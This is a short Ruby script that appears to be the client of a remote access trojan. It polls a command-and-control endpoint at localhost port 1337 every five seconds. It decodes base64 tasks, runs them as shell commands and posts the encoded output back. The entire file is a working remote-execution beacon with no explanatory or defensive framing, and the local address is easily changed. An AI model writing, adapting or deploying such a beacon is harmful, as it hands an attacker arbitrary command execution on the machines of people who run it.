require 'base64'
while true
  task = `curl -s http://localhost:1337/api/rats/myrat123/get_task`
  if task != '' then
    task_id = task.split(':')[0]
    task = task.split(':')[1]
    output = `#{Base64.decode64(task)}`
    `curl -s -X POST -d "#{Base64.encode64(output)}" http://localhost:1337/api/tasks/#{task_id}/task_io`
  end
  sleep 5
end
